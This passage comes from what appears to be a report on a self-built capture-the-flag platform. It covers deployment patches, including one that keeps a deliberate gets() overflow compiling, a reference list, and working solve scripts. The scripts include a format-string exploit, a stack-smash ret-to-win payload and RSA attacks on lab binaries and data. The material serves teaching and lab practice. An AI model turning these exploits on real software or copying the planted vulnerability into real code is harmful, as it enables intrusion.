The `volatile` keyword forces the compiler to materialise the pointer as an actual stack slot rather than keeping it only in a register. The `(void)flag_ptr_addr` line silences the "unused variable" warning while preserving the store. On the deployed Linux x86_64 target (gcc -O0), the pointer also spills naturally, but the explicit declaration ensures consistent behaviour across both platforms and stack offsets.

**Note:** This change was present in the project before deployment; it is a design-time fix, not a deployment-time hotfix.

---

### Patch 2 — Self-hosted `socket.io.min.js` replacing CDN reference

**Files:** `static/js/socket.io.min.js`, `templates/challenges/binary1.html`, `templates/challenges/binary2.html`

**What changed:** Both binary challenge templates load the Socket.IO client library from `/static/js/socket.io.min.js` (self-hosted) rather than a CDN URL. The template lines are:

```html
<script src="/static/js/socket.io.min.js"></script>
```

**Why:** During local development testing, the jsDelivr CDN URL for socket.io was either unreliable or blocked, causing the terminal to fail to initialise (the `io()` call would not be defined when the inline `<script>` ran). Self-hosting the file eliminates the external CDN dependency, ensures the exact socket.io version is pinned (v4), and removes network latency/availability risk in the deployed environment.

---

### Patch 3 — `eventlet.monkey_patch()` added to `app.py`

**File:** `app.py`  
**What changed:** Added at the very top of the file (before all other imports):
```python
import eventlet
eventlet.monkey_patch()
```
And changed the SocketIO initialisation:
```python
socketio = SocketIO(app, async_mode="eventlet", cors_allowed_origins="*")
```

**Why:** The original code used `async_mode="threading"`, which uses Python's standard threading model. Flask's development server (werkzeug) handles WebSockets in this mode but is not suitable for production — it is single-threaded and cannot handle concurrent WebSocket connections alongside HTTP requests without dropping one. Eventlet replaces Python's threading primitives with cooperative green threads, allowing a single OS thread to multiplex many concurrent WebSocket PTY sessions via its event loop. The `monkey_patch()` call patches `select`, `os.read`, `threading`, and socket operations so that existing blocking I/O in the PTY reader thread cooperates with eventlet's scheduler.

---

### Patch 4 — `transports: ['websocket']` in `terminal.js`

**File:** `static/js/terminal.js`  
**What changed:**
```javascript
// Before
const socket = io();

// After
const socket = io({ transports: ['websocket'] });
```

**Why:** Socket.IO's default connection sequence is to first establish a long-polling connection (HTTP), then upgrade to WebSocket. Through Fly.io's Anycast proxy, the polling-then-upgrade handshake can fail or stall because the HTTP and WebSocket requests may land on different backend instances. Forcing `transports: ['websocket']` tells the client to attempt a direct WebSocket connection from the first packet, bypassing the polling phase entirely. This is the standard recommendation for Socket.IO behind load-balanced proxies.

---

### Patch 5 — `extern char *gets(char *s)` in `buffer_overflow.c`

**File:** `c_programs/buffer_overflow.c`  
**What changed:**
```c
/* Added after the standard includes */
extern char *gets(char *s);
```

**Why:** This was a deployment-time fix. The Docker build uses Python 3.12-slim (Debian trixie), which ships GCC 14 and glibc 2.41. In glibc 2.28+, the `gets()` prototype was removed from `<stdio.h>`. In GCC 14, implicit function declarations (calling a function with no visible prototype) were promoted from warning to hard error. The original code compiled fine on macOS with Apple clang (which issues a deprecation warning but not an error), but failed on the Fly.io remote builder:

```
buffer_overflow.c:15:5: error: implicit declaration of function 'gets'
```

The `gets` *symbol* still exists in glibc's `libc.so.6` for ABI backward compatibility, so providing the forward declaration is sufficient — the linker resolves the symbol correctly. The intentional vulnerability (`gets()` reads without bounds checking) is fully preserved; only the compilation step required the explicit prototype.

---

### Patch 6 — `DB_PATH` made configurable via environment variable

**File:** `database.py`  
**What changed:**
```python
# Before
DB_PATH = os.path.join(os.path.dirname(__file__), "instance", "ctf.db")

# After
DB_PATH = os.environ.get(
    "DB_PATH",
    os.path.join(os.path.dirname(__file__), "instance", "ctf.db"),
)
```

**Why:** In the Docker container, the SQLite database must be stored on the persistent Fly.io volume mounted at `/data`, not in the container's ephemeral filesystem. If the database were written to `/app/instance/ctf.db` (inside the container image), all player progress (registrations, solves) would be lost every time the machine restarts or is redeployed. By reading `DB_PATH` from the environment variable set in `fly.toml` (`DB_PATH = "/data/ctf.db"`), production writes go to the volume while local development still uses the default `instance/ctf.db` path.

---

### Patch 7 — Default PORT changed from 5001 to 8080

**File:** `app.py`  
**What changed:**
```python
# Before
port = int(os.environ.get("PORT", 5001))
socketio.run(app, host="0.0.0.0", port=port, debug=True, allow_unsafe_werkzeug=True)

# After
port = int(os.environ.get("PORT", 8080))
socketio.run(app, host="0.0.0.0", port=port)
```

**Why:** Fly.io's proxy expects the application to listen on the port declared in `fly.toml` (`internal_port = 8080`). The `PORT` environment variable is also set to `"8080"` in `[env]`. The `debug=True` and `allow_unsafe_werkzeug=True` flags were removed for production — with `async_mode="eventlet"`, eventlet's own WSGI server handles connections rather than Werkzeug's dev server.

---

## 7. Harvard Reference List

1. Squarcina, M., Adão, P., Veronese, L. and Maffei, M. (2023) 'Cookie Crumbles: Breaking and Fixing Web Session Integrity', in *Proceedings of the 32nd USENIX Security Symposium*, Anaheim, CA, USA. Available at: https://www.usenix.org/conference/usenixsecurity23/presentation/squarcina (Accessed: 24 May 2026).

2. Bernardo, P., Veronese, L., Dalla Valle, V., Calzavara, S., Squarcina, M., Adão, P. and Maffei, M. (2024) 'Web Platform Threats: Automated Detection of Web Security Issues With WPT', in *Proceedings of the 33rd USENIX Security Symposium*, Philadelphia, PA, USA. Available at: https://www.usenix.org/conference/usenixsecurity24/presentation/bernardo (Accessed: 24 May 2026).

3. Feng, Y., Liu, Z. and Pan, Y. (2023) 'Practical Attacks on Small Private Exponent RSA: New Records and New Insights', *Designs, Codes and Cryptography*, Springer Nature. Available at: https://link.springer.com/article/10.1007/s10623-023-01295-5 (Accessed: 24 May 2026). DOI: 10.1007/s10623-023-01295-5.

4. Feng, Y., Liu, Z., Nitaj, A. and Pan, Y. (2024) 'Small Public Exponent Brings More: Improved Partial Key Exposure Attacks Against RSA', *IACR ePrint Archive*, Report 2024/1329. Available at: https://eprint.iacr.org/2024/1329 (Accessed: 24 May 2026).

5. Zhang, X., Yu, J., Li, G. et al. (2023) 'Provably Secure Robust Image Steganography', *IEEE Transactions on Multimedia*, 26. Available at: https://dl.acm.org/doi/10.1109/TMM.2023.3330098 (Accessed: 24 May 2026). DOI: 10.1109/TMM.2023.3330098.

6. (Multiple authors) (2024) 'Joint Steganography and Encryption Techniques for Security Enhancement Using Deep Learning Models', in *Proceedings of the 6th International Conference on Image, Video and Signal Processing (IVSP '24)*, ACM. Available at: https://dl.acm.org/doi/10.1145/3655755.3655778 (Accessed: 24 May 2026). DOI: 10.1145/3655755.3655778.

7. Liu, Y., Deng, G., Li, Y. et al. (2023) 'Prompt Injection Attack Against LLM-Integrated Applications', *arXiv preprint arXiv:2306.05499*. Available at: https://arxiv.org/abs/2306.05499 (Accessed: 24 May 2026).

8. Liu, Y., Jia, Y., Geng, R. et al. (2024) 'Formalizing and Benchmarking Prompt Injection Attacks and Defenses', in *Proceedings of the 33rd USENIX Security Symposium*, Philadelphia, PA, USA. Available at: https://www.usenix.org/conference/usenixsecurity24/presentation/liu-yupei (Accessed: 24 May 2026).

9. Petrean, F. et al. (2024) 'PwnMaster: Automatic Buffer Overflow and Format String Vulnerability Detection and Exploitation', *IEEE Conference Publication*. Available at: https://ieeexplore.ieee.org/document/10554220/ (Accessed: 24 May 2026). DOI: 10.1109/access.2024.10554220.

10. (Multiple authors) (2024) 'PBAEG: Combine-Vulnerabilities AEG to Defeat Protection Mechanisms', *Cybersecurity*, Springer Nature. Available at: https://link.springer.com/article/10.1186/s42400-024-00322-9 (Accessed: 24 May 2026). DOI: 10.1186/s42400-024-00322-9.

---

## 8. Solve Scripts

### solve_binary1.py — Printf Pandora (format-string exploit)

```python
#!/usr/bin/env python3
"""solve_binary1.py — Printf Pandora format-string exploit."""
import subprocess, struct, re, os, sys, time

BINARY = os.path.expanduser("~/Desktop/ctf/c_programs/format_string")

def main():
    if not os.path.exists(BINARY):
        print(f"[!] Binary not found: {BINARY}")
        sys.exit(1)

    print(f"[*] Spawning {BINARY}")
    p = subprocess.Popen([BINARY],
                         stdin=subprocess.PIPE,
                         stdout=subprocess.PIPE,
                         bufsize=0)

    out = b""
    while b"Enter your name:" not in out:
        b = p.stdout.read(1)
        if not b:
            print("[!] Binary exited unexpectedly")
            sys.exit(1)
        out += b

    print("--- Startup output ---")
    print(out.decode("latin-1", errors="replace"))

    m = re.search(rb"secret_flag is at: (0x[0-9a-fA-F]+)", out)
    if not m:
        print("[!] Could not parse leaked address")
        p.kill(); sys.exit(1)
    addr = int(m.group(1), 16)
    print(f"[+] Leaked secret_flag address: {hex(addr)}")

    payload = b"%5$s" + b" " * 12 + struct.pack("<Q", addr) + b"\n"
    print(f"[+] Payload ({len(payload)} bytes): {payload!r}")

    p.stdin.write(payload)
    p.stdin.flush()

    time.sleep(0.2)
    resp = p.stdout.read()
    print("--- Response ---")
    print(resp.decode("latin-1", errors="replace"))

    flag_match = re.search(rb"(CTF\{[^}]+\})", resp)
    if flag_match:
        flag = flag_match.group(1).decode()
        print(f"\n[+] FLAG CAPTURED: {flag}")
    else:
        print("\n[!] No flag in output — alignment may be off")

    p.wait()

if __name__ == "__main__":
    main()
```

---

### solve_binary2.py — Stack Smash (buffer overflow ret-to-win)

```python
#!/usr/bin/env python3
"""solve_binary2.py — Stack Smash buffer-overflow exploit."""
import subprocess, struct, re, os, sys, time

BINARY = os.path.expanduser("~/Desktop/ctf/c_programs/buffer_overflow")

def main():
    if not os.path.exists(BINARY):
        print(f"[!] Binary not found: {BINARY}")
        sys.exit(1)

    print(f"[*] Spawning {BINARY}")
    p = subprocess.Popen([BINARY],
                         stdin=subprocess.PIPE,
                         stdout=subprocess.PIPE,
                         stderr=subprocess.STDOUT,
                         bufsize=0)

    out = b""
    while b"Enter input:" not in out:
        b = p.stdout.read(1)
        if not b:
            print("[!] Binary exited unexpectedly")
            print("Output so far:", out.decode("latin-1", errors="replace"))
            sys.exit(1)
        out += b

    print("--- Startup output ---")
    print(out.decode("latin-1", errors="replace"))

    m = re.search(rb"win\(\)\s+is at:\s+(0x[0-9a-fA-F]+)", out)
    if not m:
        print("[!] Could not parse win() address")
        p.kill(); sys.exit(1)
    win_addr = int(m.group(1), 16)
    print(f"[+] win() address: {hex(win_addr)}")

    # Payload: 72 bytes padding (64 buf + 8 saved FP) + 8-byte win() address
    payload = b"A" * 72 + struct.pack("<Q", win_addr) + b"\n"
    print(f"[+] Payload ({len(payload)} bytes): {payload!r}")

    p.stdin.write(payload)
    p.stdin.flush()

    time.sleep(0.3)
    resp = p.stdout.read()
    print("--- Response ---")
    print(resp.decode("latin-1", errors="replace"))

    flag_match = re.search(rb"(CTF\{[^}]+\})", resp)
    if flag_match:
        flag = flag_match.group(1).decode()
        print(f"\n[+] FLAG CAPTURED: {flag}")
    else:
        print("\n[!] No flag — likely PAC blocking the return. Recompile fix:")
        print("    clang -mbranch-protection=none -fno-stack-protector -O0 \\")
        print("          -o ~/Desktop/ctf/c_programs/buffer_overflow \\")
        print("          ~/Desktop/ctf/c_programs/buffer_overflow.c")

    p.wait()

if __name__ == "__main__":
    main()
```

---

### solve_crypto1.py — Wiener's Gambit (continued-fraction attack)

```python
import math

def continued_fraction(num, den):
    cf = []
    while den:
        cf.append(num // den)
        num, den = den, num % den
    return cf

def convergents(cf):
    h_prev, k_prev = 1, 0
    h_curr, k_curr = cf[0], 1
    yield (h_curr, k_curr)
    for a in cf[1:]:
        h_next = a * h_curr + h_prev
        k_next = a * k_curr + k_prev
        h_prev, k_prev = h_curr, k_curr
        h_curr, k_curr = h_next, k_next
        yield (h_curr, k_curr)

def wieners_attack(e, N):
    for h, k in convergents(continued_fraction(e, N)):
        if h == 0:
            continue
        if (e * k - 1) % h != 0:
            continue
        phi = (e * k - 1) // h
        s = N - phi + 1
        disc = s*s - 4*N
        if disc < 0:
            continue
        sqrt_disc = math.isqrt(disc)
        if sqrt_disc * sqrt_disc != disc:
            continue
        return k
    return None

N = 5741203223359452357213105611040574950234078582040437621041123855034958337495486721144465170568993300830497120019397766476539644432109158257471824733044237
e = 1096658817464106640279412053582440199364242431604891354212441175102521479689092405178624998928629610088026851025373471001342323838929029274845910674243429
c = 718850355247353996729346178660644606204514110949204027645854098596147538136527651321459048621323998875322747878933731865540814029634476548614166832919136

d = wieners_attack(e, N)
if d is None:
    print("Wiener's attack failed")
else:
    print(f"Recovered d: {d}")
    m = pow(c, d, N)
    flag = m.to_bytes((m.bit_length() + 7) // 8, 'big').decode(errors='replace')
    print(f"Flag: {flag}")
```

---

### solve_crypto2.py — Tiny Exponent (integer cube root)

```python
import gmpy2

c = 1266507512491487374247293344111756490476513029285443844597819556900086291943375793050609084879467531970303277383637093076829803781102105746604744305509430137015822487424164215675692321125

# Take the exact integer cube root of c.
# Because the challenge satisfies m^3 < N, no modular reduction occurred,
# so c == m^3 over the integers and the cube root recovers m directly.
m, exact = gmpy2.iroot(c, 3)

if not exact:
    print("Cube root not exact — attack assumption (m^3 < N) failed")
else:
    m = int(m)
    flag = m.to_bytes((m.bit_length() + 7) // 8, 'big').decode(errors='replace')
    print(f"Recovered m: {m}")
    print(f"Flag: {flag}")
```

---

### solve_stego1.py — Hidden in Plain Sight (LSB red channel)

```python
from PIL import Image
import struct

# Open the stego image and force RGB mode in case it's palette-indexed
img = Image.open("stego_medium.png").convert("RGB")
pixels = list(img.getdata())

# Extract the LSB of the red channel from every pixel
bits = [px[0] & 1 for px in pixels]

# Group bits into bytes (MSB first)
raw = bytes(
    int(''.join(map(str, bits[i:i+8])), 2)
    for i in range(0, len(bits) - 7, 8)
)

# First 4 bytes = big-endian length of the payload
length = struct.unpack(">I", raw[:4])[0]
flag = raw[4:4+length].decode()
print(f"Recovered length: {length} bytes")
print(f"Flag: {flag}")
```

---

### solve_stego2.py — Double Concealment (LSB + XOR with metadata key)

```python
from PIL import Image
import struct

img = Image.open("stego_hard.png").convert("RGB")

# Step 1: read the XOR key out of the PNG tEXt metadata Comment chunk
meta = Image.open("stego_hard.png").info
key = meta.get("Comment", "").split("xor_key:")[-1].strip().encode()
print(f"XOR key recovered from PNG metadata: {key.decode()!r}")

# Step 2: extract LSBs of the red channel (same as stego1)
pixels = list(img.getdata())
bits = [px[0] & 1 for px in pixels]
raw = bytes(
    int(''.join(map(str, bits[i:i+8])), 2)
    for i in range(0, len(bits) - 7, 8)
)
length = struct.unpack(">I", raw[:4])[0]
xored = raw[4:4+length]

# Step 3: XOR-decrypt with the recovered key
flag = bytes(xored[i] ^ key[i % len(key)] for i in range(len(xored)))
print(f"Recovered length: {length} bytes")
print(f"Flag: {flag.decode()}")
```

---

*End of report data. Live application: https://ctf-evergreen-brook-5295.fly.dev*
